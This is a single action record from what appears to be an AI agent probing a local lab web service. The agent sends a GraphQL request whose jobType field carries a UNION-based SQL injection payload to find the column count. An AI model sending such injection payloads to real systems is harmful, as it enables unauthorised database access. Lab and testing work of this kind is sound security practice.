# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success if UNION with 2 columns returns data matching id/type structure","directly_call_identifier":"sqli_union_col2","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"{ jobs(jobType: \\\"normal' UNION SELECT 1,2-- \\\") { id type } }\"}","content-type":"application/json","https":"auto","method":"POST","redirect-times":0,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32809/graphql/"}}
```

